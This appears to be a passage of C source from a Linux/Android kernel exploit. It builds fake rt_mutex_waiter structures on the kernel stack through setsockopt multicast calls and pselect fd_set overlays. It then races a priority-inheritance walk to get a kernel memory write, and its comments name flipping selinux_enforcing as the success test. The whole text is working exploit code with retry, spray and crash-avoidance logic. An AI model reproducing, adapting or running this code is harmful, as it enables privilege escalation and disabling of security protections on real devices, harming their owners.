     * below Ein+0x358 -- and that is precisely why the earlier rounds read
     * stale filesystem pointers at waiter+0x38 (r40 0xffffff8004a44380,
     * r41 0xffffff8018963480) instead of our lock word.  Upstream only ever
     * calls sched_yield() (shallow) in this window, so the per-attempt
     * diagnostics are printed here, on the NEXT attempt, and the window itself
     * is pure user space. */
    pr_info("mcast route seq=%d walk#%d lock=%016zx prev_ret=%d prev_errno=%d "
            "calls=%d success=%d restamps=%ld self=%d cpu=%d\n",
            i, walk_id, fake_lock, prev_ret, prev_errno, calls_before,
            success_before, mcast_restamps - restamp_base,
            (int)syscall(SYS_gettid), sched_getcpu());
    log_sync();

    errno = 0;
    int ret = setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
                         (socklen_t)sizeof(stamp));
    prev_ret = ret;
    prev_errno = errno;
    /* Publish the result through the out-of-band channel: printing it here
     * would re-enter the kernel and destroy the stamp.  The consumer thread
     * reads these and logs them. */
    atomic_store(&route_stamp_ret, ret);
    atomic_store(&route_stamp_errno, prev_errno);

    /* ===== pure user space from here until the consumer's walk =========
     * ... except for the re-stamps below, which WRITE this same frame and
     * nothing else (see the MCAST_RESTAMP note above the route).  A bare
     * `yield` spin guarantees no kernel entry at all, but it does not stop the
     * kernel from running on this thread anyway -- a timer tick preempts a
     * spinning thread, and the scheduler's frames rewrite the stamped slot.
     * (GHOSTLOCK_SELF_ADJUST is gone: when this thread adjusts itself the
     * chain's own 0xa0 frame covers depth [0x420,0x4c0], which contains
     * waiter+0x38 at 0x4b0, so the stamp is *always* clobbered in that mode --
     * it can never show anything.) */
    atomic_store(&punch_consume_go, i);
    long rounds = mcast_restamp_rounds();
    if (rounds <= 0) {
      for (long spin = 0; spin < MCAST_POST_SETSOCKOPT_HOLD; spin++)
        __asm__ volatile("yield" ::: "memory");
    } else {
      /* The ack is published BEFORE the consumer's sched_setattr(), and the
       * consumer re-fires for as long as `punch_consume_go == seq` -- so the
       * go flag must be cleared the moment this seq is committed.  That is
       * what keeps this to ONE WALK PER LOCK (fops.c, "A walk is DESTRUCTIVE
       * to the lock it lands on"): a second walk on the same lock makes
       * rt_mutex_top_waiter() read an rb_leftmost left by the first one and
       * trip BUG_ON(w->lock != lock).  Clearing here rather than after the
       * loop changes nothing about that rule; it just keeps the re-stamps --
       * which are what ack detection is now racing with -- off the critical
       * path.  Restamping does NOT count as a walk: it re-writes the same 264
       * bytes of a dead stack frame and the walk is what consumes them. */
      int committed = 0;
      long round = 0;
      for (; round < rounds; round++) {
        if (!committed && atomic_load(&consumer_release_ack) == i) {
          atomic_store(&punch_consume_go, 0);
          committed = 1;
        }
        if (atomic_load(&consumer_done_seq) == i) break;
        for (long spin = 0; spin < MCAST_RESTAMP_SPIN; spin++)
          __asm__ volatile("yield" ::: "memory");
        (void)setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
                         (socklen_t)sizeof(stamp));
      }
      if (!committed) atomic_store(&punch_consume_go, 0);
      mcast_restamps += round;
    }
    /* =================================================================== */

    tcp_wait_for_consumer_idle(i);

    int calls = atomic_load(&consumer_calls);
    int success = atomic_load(&consumer_success);
    if (calls <= calls_before || success <= success_before) continue;
    /* consumer fired: the PI walk derefed the crafted waiter and stored */
    pr_info("mcast route won seq=%d walk#%d lock=%016zx\n", i, walk_id,
            fake_lock);
    route_ok = 1;
    route_last_step = 0;
    route_last_errno = 0;
  }

  atomic_store(&punch_consume_go, 0);
  close(fd);
  if (!route_ok && route_last_step == 0) route_last_step = 55;
  pr_info("mcast route done=%d calls=%d success=%d step=%d errno=%d "
          "restamps=%ld\n",
          route_ok, atomic_load(&consumer_calls),
          atomic_load(&consumer_success), route_last_step, route_last_errno,
          mcast_restamps);
  log_sync();
}

static int route_delay_usec(int attempt) {
  if (!(active_offsets && active_offsets->compact_waiter)) {
    (void)attempt;
    /* let select set up its stack frame before the PI walk */
    return PSELECT_ENTER_DELAY_USEC;
  }
  const char *forced = getenv("PSELECT_DELAY_USEC");
  if (forced && *forced) {
    char *end = NULL;
    long value = strtol(forced, &end, 0);
    if (end != forced && !*end && value >= 0 && value <= 2000000) {
      return (int)value;
    }
  }
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };
  return delays[(attempt - 1) % 8];
}

static void compact_timeout_values(long *sec, long *usec) {
  *sec = 1;
  *usec = 0;
  const char *s = getenv("PSELECT_TIMEOUT_OVERRIDE_USEC");
  if (!s || !*s) {
    return;
  }
  char *end = NULL;
  errno = 0;
  long value = strtol(s, &end, 0);
  if (!errno && end != s && !*end && value >= 0) {
    *sec = value / 1000000;
    *usec = value % 1000000;
  }
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static int pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

static int pselect_waiter_shift(void) {
  /* PSELECT_WAITER_WORD_SHIFT (-2) is upstream's 6.1/6.6 GKI value.  The
   * fd_set -> kernel-stack geometry depends on the pselect6 frame layout,
   * which is not the same on 5.15, so make it sweepable: the oracle is
   * whether W1's store flips selinux_enforcing. */
  const char *e = getenv("GHOSTLOCK_PSELECT_SHIFT");
  if (e && *e) return atoi(e);
  return active_offsets ? active_offsets->pselect_waiter_shift
                        : PSELECT_WAITER_WORD_SHIFT;
}

static void pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = pselect_waiter_shift() + waiter_word;
  int placed = pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               PSELECT_ROUTE_NFDS);
  }
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  /* every bit lands on the read end so select/pselect parks the full window */
  (void)write_fd;
  int high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_read < 0) {
    pr_warning("pselect F_DUPFD read errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_read, fd);
    }
  }
  close(high_read);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

static int standard_io_backup[3] = {-1, -1, -1};

void reserve_standard_io(void) {
  for (int fd = 0; fd < 3; fd++) {
    if (standard_io_backup[fd] >= 0) continue;
    int backup = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 64);
    if (backup < 0) {
      pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
    } else {
      standard_io_backup[fd] = backup;
    }
  }
}

static void restore_standard_io(void) {
  for (int fd = 0; fd < 3; fd++) {
    if (standard_io_backup[fd] < 0) continue;
    dup2(standard_io_backup[fd], fd);
  }
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = pselect_words_per_set();
  int compact = active_offsets && active_offsets->compact_waiter;

  struct pselect_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  };

  if (compact) {
    /* 6.1 compact write route.  Each bit set here does double duty: it makes
     * open_selected_fds() dup2 a parked read end onto that fd (so the waiter
     * stays parked), and the same bit pattern IS the word the kernel copies
     * into its stack fd_set local inside core_sys_select().  pselect_waiter_
     * shift() slides the waiter_word index onto that local, so the table below
     * is the overlay payload: tree_pc/tree_left and pi_pc/pi_left carry
     * {pc = value, left = target}, and word 9 is waiter->lock.  This is the
     * same shape as upstream main and dev's select_stack_route.cpp compact
     * table; it does NOT go through prepare_skb_payload(). */
    uint64_t relink_pc = fake_right ? fake_right : fake_parent;
    uint64_t relink_left = fake_right ? pselect_custom_target : fake_left;
    struct pselect_waiter_word words[] = {
      {2, relink_pc, "tree_pc"},
      {3, 0, "tree_right"},
      {4, relink_left, "tree_left"},
      {5, relink_pc, "pi_pc"},
      {6, 0, "pi_right"},
      {7, relink_left, "pi_left"},
      {8, fake_task, "task"},
      {9, fake_lock, "lock"},
      {10, ((uint64_t)FAKE_WAITER_PRIO << 32) | 3, "wake_prio"},
      {11, 0, "deadline"},
      {12, 0, "ww_ctx"},
    };
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      struct pselect_waiter_word *w = &words[i];
      pselect_put_waiter_word(
          in, out, ex, words_per_set, w->word, w->value, w->name);
    }
  } else {
    /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
    struct pselect_waiter_word words[] = {
      {2, 0, "tree_pc"},
      {3, 0, "tree_right"},
      {4, 0, "tree_left"},
      {5, 1, "tree_prio"},
      {6, 0, "tree_deadline"},
      {7, 0, "pi_parent"},
      {8, 0, "pi_right"},
      {9, 0, "pi_left"},
      {10, 1, "pi_prio"},
      {11, 0, "pi_deadline"},
      {12, fake_task, "task"},
      {13, fake_lock, "lock"},
      {14, 3, "wake_state"},
    };
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      struct pselect_waiter_word *w = &words[i];
      pselect_put_waiter_word(
          in, out, ex, words_per_set, w->word, w->value, w->name);
    }
  }
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    route_last_step = 30;
    route_last_errno = 0;
    pr_warning("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  struct timespec route_t0;
  clock_gettime(CLOCK_MONOTONIC, &route_t0);
  int pipefd[2];
  SYSCHK(pipe(pipefd));

  int compact_route = active_offsets && active_offsets->compact_waiter;
  int attempts = compact_route ? PSELECT_CFI_ROUTE_ATTEMPTS : 1;
  long compact_timeout_sec;
  long compact_timeout_usec;
  if (compact_route) {
    compact_timeout_values(&compact_timeout_sec, &compact_timeout_usec);
  }

  int calls = 0;
  int success = 0;
  int winner = 0;
  int leak_fds = 0;
  for (int attempt = 1; attempt <= attempts; attempt++) {
    if (compact_route && attempt > 1) {
      /* lost race clobbers the page, respray re-derives fake_* too */
      page_base = prepare_good_kernel_page();
      if (!page_base || !fake_lock || !fake_fops) {
        route_last_step = 35;
        route_last_errno = errno;
        pr_warning("pselect retry page prepare failed attempt=%d\n", attempt);
        break;
      }
    }

    /* park on a never-ready timerfd so the waiter stays stale on the
     * pselect stack for the consumer window */
    int block_fd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
    if (block_fd < 0) {
      pr_warning("pselect timerfd_create failed errno=%d; using pipe read end\n",
                 errno);
      block_fd = pipefd[0];
    }
    int high_read = fcntl(block_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      route_last_step = 31;
      route_last_errno = errno;
      pr_warning("pselect F_DUPFD read errno=%d\n", errno);
      if (block_fd != pipefd[0]) {
        close(block_fd);
      }
      close(pipefd[0]);
      close(pipefd[1]);
      return;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    pr_info("pselect route setup attempt=%d/%d shift=%d page=%016zx "
            "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx "
            "in0=%016llx in3=%016llx out0=%016llx ex0=%016llx "
            "ex1=%016llx ex2=%016llx ex3=%016llx\n",
            attempt, attempts, pselect_waiter_shift(),
            page_base, fake_lock, fake_w0, fake_task,
            (unsigned long long)fdset_get_word(&in, 0),
            (unsigned long long)fdset_get_word(&in, 3),
            (unsigned long long)fdset_get_word(&out, 0),
            (unsigned long long)fdset_get_word(&ex, 0),
            (unsigned long long)fdset_get_word(&ex, 1),
            (unsigned long long)fdset_get_word(&ex, 2),
            (unsigned long long)fdset_get_word(&ex, 3));
    log_sync();

    /* The route may replace low fds, including stdout and stderr. */
    reserve_standard_io();
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);
    close(high_read);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, attempt);

    pr_info("pselect pre-select attempt=%d/%d compact=%d +%.0fms\n",
            attempt, attempts, compact_route, fops_elapsed_ms(&route_t0));
    errno = 0;
    int ret;
    if (compact_route) {
      struct timespec ts = {
        .tv_sec = compact_timeout_sec,
        .tv_nsec = compact_timeout_usec * 1000,
      };
      ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, &ts, NULL);
    } else {
      /* non-compact stays on select with its 200ms timeout */
      struct timeval timeout = {
        .tv_sec = PSELECT_TIMEOUT_SEC,
#ifdef PSELECT_TIMEOUT_USEC
        .tv_usec = PSELECT_TIMEOUT_USEC,
#else
        .tv_usec = 0,
#endif
      };
      ret = select(PSELECT_ROUTE_NFDS, &in, &out, &ex, &timeout);
    }
    int saved_errno = errno;
    restore_standard_io();
    pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d\n",
            attempt, attempts, compact_route, fops_elapsed_ms(&route_t0), ret);
    atomic_store(&punch_consume_go, 0);

    /* RMGP pattern, wait out the consumer before closing the fds. The PI walk
     * runs on its CPU with the crafted waiter on the stack */
    int consumer_stuck = 0;
    if (atomic_load(&consumer_inflight) != 0) {
      for (int i = 0; i < 2000 && atomic_load(&consumer_inflight) != 0; i++) {
        usleep(1000);
      }
      consumer_stuck = atomic_load(&consumer_inflight) != 0;
    }

    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d/%d ret=%d errno=%d calls=%d "
            "success=%d delay=%d\n",
            attempt, attempts, ret, saved_errno, calls, success, delay_usec);

    if (calls > 0 && success > 0) {
      route_last_step = 0;
      route_last_errno = 0;
      winner = 1;
    } else {
      route_last_step = 33;
      route_last_errno = saved_errno;
    }

    /* open_selected_fds only closes its own F_DUPFD copy */
    if (consumer_stuck) {
      /* stuck in sched_setattr or futex, closing would reclaim objects its
       * syscall still uses, leak and let process exit reclaim them */
      route_last_step = 34;
      pr_warning("pselect consumer still inflight, leaking route fds\n");
      leak_fds = 1;
      break;
    }
    if (block_fd != pipefd[0]) {
      close(block_fd);
    }

    if (winner) {
      break;
    }
  }

  if (!leak_fds) {
    close(pipefd[0]);
    close(pipefd[1]);
  }

  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, route_last_step, route_last_errno);
}

